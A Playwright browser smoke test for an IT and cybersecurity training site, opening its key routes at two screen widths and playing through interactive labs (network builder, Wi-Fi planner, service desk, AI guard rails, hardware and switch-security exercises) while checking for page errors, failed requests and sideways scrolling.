// Browser smoke test (runs in CI after the build, before deploy): serves site/, opens the key routes on a desktop
// (dark theme) and a phone (light theme), and plays three journeys a learner takes: an evidence lab to the end,
// a shadowed Agency shift to "Your turn", and a route started from a home role card with its route bar.
// It fails on page errors, failed requests to the site and sideways scrolling. Deliberately small and quick: the
// fuller checks (axe, screenshots) stay in tests/browser_check.mjs, run by hand. Writes nothing into site/.
//
//   python3 build.py --offline && node tests/smoke.mjs
import { createServer } from "node:http";
import { readdirSync, readFileSync, existsSync } from "node:fs";
import { execSync } from "node:child_process";
import { createRequire } from "node:module";
import { extname, join, normalize } from "node:path";
import { measureSpacing } from "./layout_probe.mjs";

const require = createRequire(import.meta.url);
const ROOT = new URL("../site/", import.meta.url).pathname;
const TYPES = { ".webmanifest": "application/manifest+json", ".html": "text/html", ".js": "text/javascript", ".json": "application/json", ".png": "image/png", ".xml": "application/xml", ".css": "text/css", ".svg": "image/svg+xml", ".webp": "image/webp" };
const { chromium } = (() => { try { return require("playwright"); } catch { return require(execSync("npm root -g").toString().trim() + "/playwright"); } })();
const server = createServer((req, res) => {
  const p = normalize(decodeURIComponent(req.url.split("?")[0])).replace(/^(\.\.[/\\])+/, "");
  const file = join(ROOT, p.endsWith("/") ? p + "index.html" : p);
  if (!file.startsWith(ROOT) || !existsSync(file)) { res.writeHead(404); return res.end(); }
  res.writeHead(200, { "content-type": TYPES[extname(file)] || "application/octet-stream" }); res.end(readFileSync(file));
}).listen(0);
const base = `http://localhost:${server.address().port}/`;
const exe = ["/opt/pw-browsers/chromium/chrome-linux/chrome", "/opt/pw-browsers/chromium-1194/chrome-linux/chrome", "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome", "/Applications/Chromium.app/Contents/MacOS/Chromium"].find(existsSync);
const browser = await chromium.launch(exe ? { executablePath: exe } : {});
const labs = JSON.parse(readFileSync(new URL("../content/labs.json", import.meta.url), "utf8"));
const problems = [];
// Tool paths open one stop at a time and a first shift waits for the Linux path (25 Nov). Pages behind those gates are
// checked as a learner who has finished the tool paths; "tool paths and shifts start shut" checks the gates themselves.
const PATHS = (j => Array.isArray(j) ? j : j.paths)(JSON.parse(readFileSync(new URL("../content/paths.json", import.meta.url), "utf8")));
const PROGRESSED = (() => {
  const day = "2026-11-01", tool = PATHS.filter(p => p.tool);
  return { xp: 0, done: {}, missions: {}, agency: {},
    paths: Object.fromEntries(tool.map(p => [p.id, day])),
    labs: Object.fromEntries(tool.flatMap(p => (p.steps || []).filter(s => s.type === "lab").map(s => [s.id, day]))) };
})();
const GATED = r => /^#(lab-(tool|win)-|agency-)/.test(r);
// A journey that throws (a selector that never appears, say) is recorded as a problem and the rest still run.
// PART=1/3 runs a third of the routes and journeys, so three processes finish by hand in a third of the time. CI runs it whole.
const [PART, PARTS] = (process.env.PART || "1/1").split("/").map(Number); let turn = 0;
const mine = () => turn++ % PARTS === PART - 1;
const journey = async (name, fn) => { if (!mine()) return; try { await fn(); } catch (e) { problems.push(`${name}: ${e.message.split("\n")[0]}`); } };

async function open(route, width, theme, progress = GATED(route) ? PROGRESSED : null) {
  const page = await browser.newPage({ viewport: { width, height: 900 }, reducedMotion: "reduce" });
  page.setDefaultTimeout(15000);
  const where = `${route} @${width}`;
  page.on("pageerror", e => problems.push(`${where}: page error: ${e.message}`));
  page.on("response", r => { if (r.url().startsWith(base) && r.status() >= 400) problems.push(`${where}: ${r.status()} ${r.url().slice(base.length)}`); });
  // ERR_ABORTED is the browser dropping a download because the page moved on (a reload while pictures still load, on a slow
  // machine). It says nothing about the file: a missing one is a 404 above, a broken connection has its own error.
  page.on("requestfailed", r => { if (r.url().startsWith(base) && r.failure()?.errorText !== "net::ERR_ABORTED") problems.push(`${where}: failed ${r.url().slice(base.length)}`); });
  await page.addInitScript(([t, pr]) => { try { localStorage.setItem("pn-theme", t); if (pr) localStorage.setItem("patch-notes-progress", JSON.stringify(pr)); } catch (e) {} }, [theme, progress]);
  await page.goto(base + route);
  await page.waitForTimeout(400);
  return page;
}
const overflow = async (page, where) => {
  const over = await page.evaluate(() => document.documentElement.scrollWidth - innerWidth);
  if (over > 0) problems.push(`${where}: scrolls sideways by ${over}px`);
};

// 1. Key routes: every tab, a cert page, and one of each kind of activity.
const ROUTES = ["#today", "#support", "#learn", "#missions", "#work", "#service-desk", "#agency", "#exams", "#progress", "#news", "#cves", "#cert-network-plus", "#cert-security-plus", "#cert-a-plus-core-1", "#path-a-plus-core-1", "#cert-a-plus-core-2", "#path-a-plus-core-2",
  "#feedback", "#path-soc", "#path-network-engineer", "#path-ot-security", "#path-linux", "#path-windows", "#path-python", "#lab-tool-head", "#lesson-phishing", "#lesson-networking", "#lesson-computer-anatomy", "#python", "#build", "#build-network-builder", "#build-system-builder", "#build-security-builder", "#lab-win-ps-pipeline", "#lab-win-compare", "#lab-slow-network", "#lab-vlans", "#lab-network-builder", "#mission-dhcp", "#agency-shift-01", "#subnet-calc", "#lab-port-corridor", "#lab-firewall-packet", "#lab-vishing-call"];
for (const route of ROUTES) for (const [width, theme] of [[1280, "dark"], [390, "light"]]) {
  if (!mine()) continue;
  const page = await open(route, width, theme);
  if (!(await page.evaluate(() => (document.querySelector("main")?.innerText || "").trim().length > 40))) problems.push(`${route} @${width}: the page is empty`);
  await overflow(page, `${route} @${width}`);
  await page.close();
}

// The Hopper request journey follows the office build, makes its extra prerequisites explicit,
// and orders the network steps before server/service details. Part 2 explains that it builds on part 1.
// Boxes keep a gap between them, words stay whole, menus show their choice (23 Dec, the owner's screenshot of the ports stop).
await journey("spacing where parts are drawn in later", async () => {
  for (const [hash, width, press] of [["#lab-finding-the-server", 820, ["#jr-stops li:nth-child(5) button", '[data-from="remote"]']], ["#lab-sqli-log", 390, []], ["#lab-cia-incidents", 820, []],
    ["#lab-risk-gone-wrong", 820, []], ["#pbq-pt-pbq-report", 390, ['[data-act="answer"]']], ["#lesson-attack-models", 390, []]]) {
    const page = await open(hash, width);
    for (const sel of press) { await page.waitForSelector(sel); await page.click(sel); }
    await page.waitForTimeout(700);
    for (const f of await page.evaluate(measureSpacing)) problems.push(`spacing: ${hash} at ${width}: ${f}`);
    if (hash.includes("report") && !(await page.locator(".sel-full").count())) problems.push("spacing: a cut-off choice isn't written in full under its menu");
    if (hash === "#lab-finding-the-server") {  // the check itself works: take the gap away and it must notice
      await page.addStyleTag({ content: "#jr-body > *:not(#x):not(#y) { margin-top: 0 !important; }" });
      if (!(await page.evaluate(measureSpacing)).some(f => f.startsWith("boxes touch"))) problems.push("spacing: the check missed touching boxes");
    }
    await page.close();
  }
});

await journey("Hopper journey connects the foundations and orders the request path", async () => {
  const first = await open("#lab-finding-the-server", 390, "light");
  const primer = first.locator(".jr-foundations");
  if (!/same networking ideas, a different setting/i.test(await primer.innerText())) problems.push("Hopper part 1: doesn't connect the phone example to the office network the learner built");
  if (!/introduction, not the whole prerequisite/i.test(await primer.innerText())) problems.push("Hopper part 1: doesn't distinguish the Networking lesson from the full prerequisites");
  if (!(await primer.locator('a[href="#path-network-engineer"]').count())) problems.push("Hopper part 1: no link to the full Network Engineer learning sequence");
  const titles = [];
  for (let i = 0; i < 3; i++) {
    titles.push((await first.locator("#jr-title").innerText()).trim());
    if (i < 2) await first.locator('#jr-ch [data-go="1"]').click();
  }
  if (titles.join("|") !== "From a name to an address|Who has 192.168.1.1?|Hop by hop across the internet") problems.push(`Hopper part 1: unexpected opening sequence ${titles.join(" → ")}`);
  await overflow(first, "Hopper part 1 foundations @390");
  await first.close();
  const second = await open("#lab-one-request", 1280, "dark");
  const next = second.locator(".jr-foundations");
  if (!/builds on part 1/i.test(await next.innerText())) problems.push("Hopper part 2: prerequisite bridge is missing");
  if (!(await next.locator('a[href="#lab-finding-the-server"]').count())) problems.push("Hopper part 2: no link back to part 1");
  await overflow(second, "Hopper part 2 foundations @1280");
  await second.close();
});

// The redundant-switch teaching scenario: inspect the calculated roles, break a forwarding uplink,
// and confirm the alternate port becomes the root port in the live Network Builder.
await journey("STP loop prevention and recovery", async () => {
  const page = await open("#build-network-builder", 1280, "dark");
  await page.click('[data-mode="free"]');
  await page.selectOption("#nb-scenario", "redundant");
  await page.click("#nb-load");
  await page.waitForSelector(".nb-stp-summary");
  if (!/Root bridge: S1/.test(await page.locator(".nb-stp-summary").innerText())) problems.push("STP: root bridge S1 wasn't shown");
  if (!/S3 Gi0\/2 is an alternate port/.test(await page.locator(".nb-stp-summary").innerText())) problems.push("STP: alternate port wasn't explained");
  if (!(await page.locator(".nv-stp-tag").count())) problems.push("STP: the blocked physical link wasn't labelled in the diagram");
  if ((await page.locator(".nv-led.blocked").count()) !== 1) problems.push("STP: the alternate port's link light wasn't amber");
  await page.keyboard.press("p");
  if ((await page.locator(".nv-dev").count()) !== 6) problems.push("Builder: P didn't add a PC");
  await page.keyboard.press("Control+z");
  if ((await page.locator(".nv-dev").count()) !== 5) problems.push("Builder: Ctrl+Z didn't undo");
  await page.click("#nb-zin");
  if (!/1[3-9]\d%/.test(await page.locator("#nb-st-zoom").innerText())) problems.push("Builder: zoom in didn't show in the status bar");
  await page.click('.nv-dev[data-node="S2"]', { button: "right" });
  await page.click('[data-menu="console"]');
  if (await page.locator('#nb-side [data-tab="console"]').getAttribute("aria-selected") !== "true") problems.push("Builder: the right-click menu didn't open the command line");
  await page.click('[data-stp-inspect="S3"]');
  if (!/alternate\s+blocking/.test(await page.locator("#nb-out").innerText())) problems.push("STP: switch CLI didn't show the alternate blocking port");
  await page.locator('.nv-dev[data-node="S1"]').click();
  await page.locator('[data-port="Gi0/2"][data-pk="shutdown"]').check();
  await page.click('[data-stp-inspect="S3"]');
  if (!/root\s+forwarding/.test(await page.locator("#nb-out").innerText())) problems.push("STP: alternate port wasn't promoted after the forwarding uplink failed");
  await page.close();
});

// The packet view and live tables: step a first ping hop by hop, then read what the switch learned.
await journey("step a ping through the network builder", async () => {
  for (const width of [1280, 390]) {
    const page = await open("#build-network-builder", width, "dark");
    await page.click('[data-mode="free"]');
    await page.selectOption("#nb-scenario", "redundant");
    await page.click("#nb-load");
    await page.click('.nv-dev[data-node="PC1"]');
    await page.click('[data-trace="PC2"]');
    const next = '#nb-trace [data-tr="next"]:not([disabled])';
    await page.click(next);
    if (!/ARP/.test(await page.locator("#nb-trace").innerText())) problems.push(`Packet view @${width}: the second step didn't ask with ARP`);
    for (let i = 0; i < 20 && await page.locator(next).count(); i++) await page.click(next);
    if (!/receives the ping/.test(await page.locator("#nb-trace h3").innerText())) problems.push(`Packet view @${width}: didn't end with PC2 receiving the ping`);
    await page.click('.nv-dev[data-node="S1"]');
    await page.click('#nb-side [data-tab="tables"]');
    if ((await page.locator("#nb-side .nb-tbl tbody tr").count()) < 2) problems.push(`Packet view @${width}: S1's MAC table didn't fill`);
    await page.click('.nv-dev[data-node="PC1"]');
    if (!/PC2/.test(await page.locator("#nb-side .nb-tbl").innerText())) problems.push(`Packet view @${width}: PC1's ARP cache didn't show PC2`);
    await overflow(page, `packet view @${width}`);
    await page.close();
  }
});

// Editing comforts: pick the port for a cable, select two PCs, duplicate them, delete them, and the reach list
// following a new address as it's typed.
await journey("choose ports and edit several devices in the network builder", async () => {
  for (const width of [1280, 390]) {
    const page = await open("#build-network-builder", width, "dark");
    await page.click('[data-mode="free"]');
    await page.selectOption("#nb-scenario", "starter");
    await page.click("#nb-load");
    await page.click('[data-add="switch"]');
    await page.click("#nb-connect");
    await page.click('.nv-dev[data-node="S1"]');
    await page.click('.nv-dev[data-node="S2"]');
    if (!(await page.locator("#nb-pp").isVisible())) problems.push(`Builder ports @${width}: Connect didn't offer a port choice`);
    else {
      const want = await page.locator('#nb-pp [data-pp="S1"] option').last().textContent();
      await page.selectOption('#nb-pp [data-pp="S1"]', want);
      await page.click('#nb-pp [type="submit"]');
      await page.keyboard.press("Escape");
      await page.click('.nv-dev[data-node="S1"]');
      if (!new RegExp(`${want} → S2`).test(await page.locator("#nb-side .nb-cables").innerText())) problems.push(`Builder ports @${width}: the cable didn't use ${want}`);
    }
    await page.click('.nv-dev[data-node="PC1"]');
    await page.click('.nv-dev[data-node="PC2"]', { modifiers: ["Shift"] });
    if (!/2 devices/.test(await page.locator("#nb-st-sel").innerText())) problems.push(`Builder edit @${width}: Shift+click didn't select two`);
    const n = await page.locator(".nv-dev").count();
    await page.click('#nb-side [data-grp="dup"]');
    if ((await page.locator(".nv-dev").count()) !== n + 2) problems.push(`Builder edit @${width}: Duplicate didn't add two devices`);
    await page.click('#nb-side [data-grp="del"]');
    if ((await page.locator(".nv-dev").count()) !== n) problems.push(`Builder edit @${width}: Delete all didn't remove the copies`);
    await page.click('.nv-dev[data-node="PC1"]');
    await page.fill('#nb-side [data-k="ip"]', "198.51.100.7");
    if (!/✗ PC2/.test(await page.locator("#nb-side .nb-reach").innerText())) problems.push(`Builder edit @${width}: the reach list didn't follow the new address`);
    await overflow(page, `builder editing @${width}`);
    await page.close();
  }
});

// Fix it: a broken network from a user's ticket, fixed by hand (counts), then one fixed for you (doesn't count).
await journey("fix a broken network from a ticket", async () => {
  for (const width of [1280, 390]) {
    const page = await open("#build-network-builder", width, "dark");
    await page.click('[data-mode="fix"]');
    if (!/NET-2101/.test(await page.locator("#nb-fix").innerText())) problems.push(`Fix it @${width}: the first ticket didn't open`);
    if (await page.locator(".nb-check-panel").isVisible()) problems.push(`Fix it @${width}: Things to check gives the answer away`);
    await page.click('#nb-fix [data-fx="hint"]');
    if (!(await page.locator("#nb-fix .nb-fx-hint").count())) problems.push(`Fix it @${width}: Hint showed nothing`);
    await page.click('.nv-dev[data-node="PC3"]');
    await page.fill('#nb-side [data-k="ip"]', "192.168.1.30");
    await page.waitForSelector("#nb-fix .nb-fx-win", { timeout: 5000 }).catch(() => problems.push(`Fix it @${width}: correcting PC3's address didn't close the ticket`));
    if (!/✓ NET-2101/.test(await page.locator("#nb-fix .nb-fx-list").innerText())) problems.push(`Fix it @${width}: the fixed ticket wasn't ticked`);
    await page.click('[data-fx-open="shut-port"]');
    await page.click('#nb-fix [data-fx="do"]');
    if (!/Fixed for you/.test(await page.locator("#nb-fix").innerText())) problems.push(`Fix it @${width}: Fix it for me didn't fix NET-2102`);
    if (/✓ NET-2102/.test(await page.locator("#nb-fix .nb-fx-list").innerText())) problems.push(`Fix it @${width}: a ticket fixed for you counted as solved`);
    await overflow(page, `fix it @${width}`);
    await page.close();
  }
});

// The Wi-Fi planner (wireless lesson's Explore view): drag an access point, then fix the plan by hand to every goal.
await journey("plan the Wi-Fi by hand", async () => {
  for (const width of [1280, 390]) {
    const page = await open("#lesson-wireless", width, width > 600 ? "dark" : "light");
    await page.waitForSelector('.wf-ap[data-ap="AP-3"]');
    const at = () => page.locator('.wf-ap[data-ap="AP-3"]').getAttribute("transform");
    await page.locator('.wf-ap[data-ap="AP-3"]').scrollIntoViewIfNeeded();
    const before = await at(), box = await page.locator('.wf-ap[data-ap="AP-3"] rect').boundingBox();
    await page.mouse.move(box.x + box.width / 2, box.y + box.height / 2); await page.mouse.down();
    await page.mouse.move(box.x + box.width / 2 - 40, box.y + box.height / 2 - 40, { steps: 5 }); await page.mouse.up();
    if ((await at()) === before) problems.push(`wifi @${width}: dragging AP-3 didn't move it`);
    await page.click(".wf-acts [data-wf=reset]");
    for (const [ap, ch, pw] of [["AP-1", "1", "medium"], ["AP-2", "6", "medium"], ["AP-3", "11", "low"]]) {
      await page.click(`.wf-tab[data-sel="${ap}"]`); await page.selectOption("[data-chan]", ch); await page.click(`[data-power="${pw}"]`);
    }
    await page.click('[data-sec="wpa3p"]');
    if ((await page.locator(".wf-goals li.met").count()) !== 4) problems.push(`wifi @${width}: the hand-made plan didn't meet all four goals`);
    if (!/Every goal met/.test(await page.locator(".wf-out").innerText())) problems.push(`wifi @${width}: no "Every goal met" line`);
    await overflow(page, `wifi @${width}`);
    await page.close();
  }
});

// The service desk (8 Dec): work the lockout ticket by hand, the way a 1st line technician would: priority, a call-back
// before unlocking, the lockout source, the fix on her phone, then close it. A step for a higher line is refused.
await journey("work a service desk ticket by hand", async () => {
  for (const width of [1280, 390]) {
    const page = await open("#lab-service-desk-1", width, width > 600 ? "dark" : "light");
    await page.evaluate(() => { try { localStorage.removeItem("pn-desk:service-desk-1"); } catch {} });
    // A fresh shift opens on the sign-in screen with the manager's briefing (10 Dec).
    if (await page.locator(".hd-signin [data-start]").isVisible().catch(() => false)) {
      if (!(await page.locator(".hd-si-brief .dk-msg").count())) problems.push(`desk @${width}: the sign-in screen has no briefing`);
      await page.click(".hd-signin [data-start]");
    }
    await page.waitForSelector('.hd-qitem[data-open="lockout"]', { state: "visible" });
    await page.click('.hd-qitem[data-open="lockout"]');
    await page.selectOption('select[data-set="impact"]', "low");
    await page.selectOption('select[data-set="urgency"]', "high");
    if (!/P3/.test(await page.locator(".hd-pnow").innerText())) problems.push(`desk @${width}: low impact, high urgency didn't give P3`);
    await page.click('[data-act="do"][data-id="unlock"]');
    if (!(await page.locator(".hd-say").count())) problems.push(`desk @${width}: unlocking before a call-back wasn't stopped`);
    for (const [k, id] of [["ask", "changed"], ["ask", "devices"], ["look", "dir"], ["ask", "callback"], ["look", "event"], ["do", "unlock"], ["do", "wifi"]]) {
      await page.click(`[data-act="${k}"][data-id="${id}"]`);
    }
    await page.check('input[name="hd-out"][value="resolve"]');
    await page.check('input[name="hd-cause"][value="oldpw"]');
    await page.locator('input[name="hd-reply"]').first().check();
    await page.click(".hd-form button[type=submit]");
    await page.waitForSelector(".hd-debrief");
    const head = await page.locator(".hd-debrief h3").innerText(), m = head.match(/(\d+) of (\d+)/);
    if (!m || m[1] !== m[2]) problems.push(`desk @${width}: a perfect lockout ticket scored "${head}"`);
    // Work one ticket again (10 Dec): asks first; "Keep it" keeps the review, "Yes" opens it fresh and the rest stays.
    await page.click('[data-askredo="lockout"]');
    await page.click('[data-keepredo="lockout"]');
    if (!(await page.locator(".hd-debrief").count())) problems.push(`desk @${width}: "Keep it" lost the ticket review`);
    await page.click('[data-askredo="lockout"]');
    await page.click('[data-redo="lockout"]');
    await page.waitForSelector('select[data-set="impact"]:not([disabled])').catch(() => problems.push(`desk @${width}: working the ticket again didn't reopen it`));
    if (await page.locator(".hd-debrief").count()) problems.push(`desk @${width}: the reopened ticket still shows its review`);
    if (!/^0 of/.test(await page.locator(".hd-count").innerText())) problems.push(`desk @${width}: the reopened ticket still counts as closed`);
    await page.click('.hd-qitem[data-open="printing"]');
    await page.click('[data-act="do"][data-id="spooler"]');
    if (!/3rd line|Infrastructure/.test(await page.locator(".hd-say").innerText().catch(() => ""))) problems.push(`desk @${width}: a 3rd line step wasn't refused on 1st line`);
    // Start again from the desk itself (10 Dec, the owner: "no reset options"): it asks first, "Keep my work" keeps it.
    await page.click("[data-askrestart]");
    await page.click("[data-keep]");
    if (await page.locator(".hd-signin [data-start]").isVisible()) problems.push(`desk @${width}: "Keep my work" started the shift again`);
    await page.click("[data-askrestart]");
    await page.click("[data-restart]");
    await page.waitForSelector(".hd-signin [data-start]", { state: "visible" }).catch(() => problems.push(`desk @${width}: starting again didn't go back to the sign-in`));
    if (await page.evaluate(() => { try { return localStorage.getItem("pn-desk:service-desk-1"); } catch { return null; } })) problems.push(`desk @${width}: starting again kept the save`);
    await overflow(page, `desk @${width}`);
    await page.close();
  }
});

// The AI assistant sandbox: one guard rail isn't enough; three layers stop every version.
await journey("run the AI assistant with guard rails", async () => {
  for (const width of [1280, 390]) {
    const page = await open("#lesson-ai-security", width, width > 600 ? "dark" : "light");
    await page.waitForSelector(".ai-glist [data-g]");
    await page.click('[data-g="spotlight"]'); await page.click("[data-run]");
    if ((await page.locator(".ai-res.stopped").count()) !== 0) problems.push(`ai @${width}: spotlighting alone stopped something`);
    await page.click("[data-clear]");
    for (const g of ["strip", "approve", "verify"]) await page.click(`[data-g="${g}"]`);
    if (!(await page.locator('[data-g="images"]').isDisabled())) problems.push(`ai @${width}: a fourth guard rail wasn't disabled`);
    await page.click("[data-run]");
    if ((await page.locator(".ai-res.stopped").count()) !== 3) problems.push(`ai @${width}: three layers didn't stop all three`);
    await page.click('.ai-res[data-ver="pay"]');
    if (!/Stopped by a process/.test(await page.locator(".ai-out").first().innerText())) problems.push(`ai @${width}: the fake approval trace didn't open`);
    await overflow(page, `ai @${width}`);
    await page.close();
  }
});

// The decoy, supplier and evidence labs (23 Dec), worked by hand to the finish, and the AI lesson's walk-through.
await journey("set a decoy, choose a supplier, save the evidence", async () => {
  for (const width of [1280, 390]) {
    const theme = width > 600 ? "dark" : "light", press = async (page, attr, ids) => { for (const id of ids) await page.click(`[data-${attr}="${id}"]`); };
    const tally = async (page, want, what) => { const got = await page.locator(".dl-n").innerText(); if (got !== want) problems.push(`${what} @${width}: ${got}, not ${want}`); };
    let page = await open("#lab-decoy-file", width, theme);
    await page.waitForSelector("#dc-go");
    const week = async (...set) => { await press(page, "dc", set); await page.click("#dc-go"); };
    await week("name:tempt", "place:it"); await tally(page, "1/5", "decoy: the bait");
    await week("ignore:account"); if (!/walked past/.test(await page.locator("#dc-out").innerText())) problems.push(`decoy @${width}: ignoring the account everywhere still caught them`);
    await week("ignore:pair", "inside:fake"); await press(page, "dcmove", ["look"]); await tally(page, "4/5", "decoy: a wrong first move");
    await press(page, "dcmove", ["contain"]); await tally(page, "5/5", "decoy");
    await overflow(page, `decoy @${width}`); await page.close();
    page = await open("#lab-choose-a-supplier", width, theme);
    await page.waitForSelector("[data-req]");
    await press(page, "req", ["rfq", "rfp"]); await press(page, "ask", ["promise", "cert", "report", "pentest", "data", "owner", "breach", "exit"]);
    await press(page, "cell", ["merrow:exit", "tallis:cert", "corbel:owner"]); await tally(page, "3/4", "supplier: ruled out");
    await press(page, "clause", ["sla", "notice", "audit", "subs", "exit", "never"]); await page.click("#sp-go"); await tally(page, "3/4", "supplier: an empty promise in the contract");
    await press(page, "clause", ["never"]); await page.click("#sp-go"); await tally(page, "4/4", "supplier");
    await overflow(page, `supplier @${width}`); await page.close();
    page = await open("#lab-save-the-evidence", width, theme);
    await page.waitForSelector("[data-ev]");
    await press(page, "ev", ["off", "memory"]); await tally(page, "0/5", "evidence: power off first");
    await page.click("#ev-again"); await press(page, "ev", ["live", "isolate", "memory", "off", "image", "hash", "logs", "hold", "bag"]); await tally(page, "5/5", "evidence");
    await overflow(page, `evidence @${width}`); await page.close();
    page = await open("#lesson-ai-security", width, theme);
    await page.click('[data-view="explainer"]'); await page.click('.xc-aifaults [data-xs="poison"]'); await page.click('.xc-aifaults [data-xo="vet"]');
    if (!/^Dealt with/.test(await page.locator(".xc-aifaults .xc-verdict").innerText())) problems.push(`ai faults @${width}: checked data didn't stop poisoning`);
    await page.click('[data-view="diagram"]'); if (!(await page.locator("#l-concept").isVisible())) problems.push(`ai @${width}: the diagram view is gone`);
    await overflow(page, `ai faults @${width}`); await page.close();
  }
});

// The exam-gap labs (24 Dec), worked by hand: the wrong turns teach, and each finishes.
await journey("build a PC, pull drives, run cables, set permissions, clean a PC, lock a switch, route around a cut", async () => {
  for (const width of [1280, 390]) {
    const theme = width > 600 ? "dark" : "light";
    const lab = async (id, ready) => { const page = await open(`#lab-${id}`, width, theme); await page.waitForSelector(ready); return page; };
    const press = async (page, attr, ids) => { for (const x of ids) await page.click(`[data-${attr}="${x}"]`); };
    const tally = async (page, want, what) => { const got = await page.locator(".dl-n").innerText(); if (got !== want) problems.push(`${what} @${width}: ${got}, not ${want}`); };
    const says = async (page, re, what) => { const t = await page.locator(".dl-said").last().innerText(); if (!re.test(t)) problems.push(`${what} @${width}: said "${t.slice(0, 80)}"`); };
    const done = async (page, what) => { await overflow(page, `${what} @${width}`); await page.close(); };
    let page = await lab("parts-that-fit", "#bn-go"); const go = async (attr, ids) => { await press(page, attr, ids); await page.click("#bn-go"); };
    await page.click("#bn-go"); await says(page, /doesn't go together/, "parts: start");
    await go("pt", ["cpu:lga1700", "ram:pair", "drive:nvme"]); await tally(page, "2/6", "parts: starts on 450 W");
    await go("pt", ["slots:ab", "psu:w750", "fw:full"]); await tally(page, "6/6", "parts"); await done(page, "parts");
    page = await lab("run-the-cable", "#bn-go");
    await go("cr", ["job:lift", "cable:cat6"]); await says(page, /losing data/, "cable: the motor"); await go("cr", ["cable:cat6a"]); await go("cr", ["job:desk", "cable:cat6"]);
    await go("cr", ["job:rack", "cable:dac", "end:bare"]); await go("cr", ["job:hall", "cable:om3", "end:sr"]); await go("cr", ["job:site", "cable:os2", "end:lr"]); await tally(page, "5/5", "cable"); await done(page, "cable");
    page = await lab("share-and-folder", "#bn-go");
    await page.click("#bn-go"); await tally(page, "1/4", "shares: as it is"); await go("sr", ["share:change", "temps:none", "staff:read", "managers:modify"]); await tally(page, "4/4", "shares"); await done(page, "shares");
    page = await lab("lock-the-switch", "#bn-go");
    await go("sd", ["sec:two"]); await says(page, /attack works/, "switch: port security refused"); await go("sd", ["mode:vlan"]); await go("sd", ["attack:hop", "snoop:trust"]); await go("sd", ["attack:dhcp", "dai:on"]); await go("sd", ["attack:arp"]);
    await go("sd", ["attack:plug", "nac:on"]); await tally(page, "6/6", "switch"); await done(page, "switch");
    page = await lab("pull-a-drive", "[data-rd]");
    await press(page, "rd", ["level:0", "pull:1", "level:5", "pull:2", "swap:2", "level:6", "pull:0", "pull:1", "level:10", "pull:0", "pull:2", "level:10", "pull:0", "pull:1", "ticket", "swap:2", "backup", "delete", "restore"]); await tally(page, "6/6", "raid"); await done(page, "raid");
    page = await lab("clean-the-pc", "[data-cp]");
    await press(page, "cp", ["net", "scan"]); await says(page, /Removed, then back/, "clean: too soon"); await page.click("#cp-again");
    await press(page, "cp", ["tasks", "browser", "net", "restoreoff", "defs", "safe", "scan", "reset", "updates", "restoreon", "teach"]); await tally(page, "5/5", "clean"); await done(page, "clean");
    page = await lab("which-way-out", "[data-rtq]");
    for (const [n, k] of ["10.20.5.0/24", "0.0.0.0/0", "D", "21"].entries()) { await page.click(`[data-rtq="${k}"]`); if (n < 3) await page.click("#rt-q .btn.brand"); }
    await press(page, "rt", ["r1:one"]); await page.click("#rt-go"); await says(page, /slow link/, "routes: distance 1");
    await press(page, "rt", ["r1:float", "r2:float"]); await page.click("#rt-go"); await press(page, "rt", ["fibre:cut"]); await page.click("#rt-go"); await tally(page, "5/6", "routes: the backup");
    await press(page, "rt", ["fibre:up", "to:empty"]); await page.click("#rt-go"); await press(page, "rt", ["drop:on"]); await page.click("#rt-go"); await tally(page, "6/6", "routes"); await done(page, "routes");
  }
});

// The pick-and-see Explore views (11 Dec): ticking by hand changes the verdict; the budget holds; the good plan is good.
await journey("pick and see in the lesson Explore views", async () => {
  for (const width of [1280, 390]) {
    const theme = width > 600 ? "dark" : "light";
    let page = await open("#lesson-malware", width, theme);
    await page.waitForSelector('.xc-malware [data-xo="allow"]');
    await page.click('[data-xo="allow"]');
    if (!/^Stopped/.test(await page.locator(".xc-verdict").innerText())) problems.push(`explore malware @${width}: allowlisting didn't stop the virus`);
    await page.click('.xc-scen [data-xs="worm"]');
    if (!/whole office/i.test(await page.locator(".xc-verdict").innerText())) problems.push(`explore malware @${width}: allowlisting alone stopped the worm`);
    await page.click('[data-xo="patch"]');
    if (!(await page.locator('[data-xo="edr"]').isDisabled())) problems.push(`explore malware @${width}: a third defence wasn't disabled`);
    if ((await page.locator(".xc-res.good").count()) !== 5) problems.push(`explore malware @${width}: allowlisting plus patching didn't stop all five`);
    await overflow(page, `explore malware @${width}`); await page.close();
    page = await open("#lesson-osint", width, theme);
    await page.waitForSelector('.xc-osint [data-xo="privacy"]');
    for (const f of ["privacy", "password", "verify"]) await page.click(`[data-xo="${f}"]`);
    if (!/Nothing left to use/.test(await page.locator(".xc-verdict").innerText())) problems.push(`explore osint @${width}: the three fixes didn't break every attack`);
    if ((await page.locator(".os-pill.gone").count()) !== 6) problems.push(`explore osint @${width}: hidden footprint not marked private`);
    await overflow(page, `explore osint @${width}`); await page.close();
    for (const [id, k] of [["frameworks", "frameworks"], ["supply-chain", "supply"], ["law", "law"]]) {
      page = await open("#lesson-" + id, width, theme);
      await page.waitForSelector(`.xc-${k} .xc-o`);
      await page.click(".xc [data-xbest]");
      if (/&#39;|&amp;|undefined/.test(await page.locator(".xc").innerText())) problems.push(`explore ${id} @${width}: escaped or machine text showing`);
      if (!/^(A good fit|Right duties|Got in, but contained|Stopped)/.test(await page.locator(".xc-verdict").innerText())) problems.push(`explore ${id} @${width}: the good plan wasn't good`);
      await page.click(".xc [data-xclear]");
      if ((await page.locator('.xc-o[aria-pressed="true"]').count()) !== 0) problems.push(`explore ${id} @${width}: Start again left picks`);
      await overflow(page, `explore ${id} @${width}`); await page.close();
    }
    page = await open("#lesson-nation-state", width, theme);
    await page.waitForSelector('.xc-apt [data-xo="hunt"]');
    for (const d of ["patch", "segment", "hunt"]) await page.click(`[data-xo="${d}"]`);
    if ((await page.locator(".xc-res.good").count()) !== 4) problems.push(`explore apt @${width}: patch, separate and hunt didn't cover all four stages`);
    await overflow(page, `explore apt @${width}`); await page.close();
    page = await open("#lesson-linux", width, theme);
    await page.waitForSelector("#lx-in");
    await page.fill("#lx-in", "ls");
    await page.press("#lx-in", "Enter");
    if (!/notes\.txt/.test(await page.locator("#lx-out").innerText())) problems.push(`explore linux @${width}: ls didn't list the home folder`);
    if ((await page.locator(".lx-job.got").count()) !== 1) problems.push(`explore linux @${width}: listing the folder didn't finish the job`);
    await page.fill("#lx-in", 'grep "Failed password" /var/log/auth.log | wc -l');
    await page.press("#lx-in", "Enter");
    if (!/(?:^|\n)4(?:\n|$)/.test(await page.locator("#lx-out").innerText())) problems.push(`explore linux @${width}: the pipe didn't count 4 failed passwords`);
    await overflow(page, `explore linux @${width}`); await page.close();
  }
});

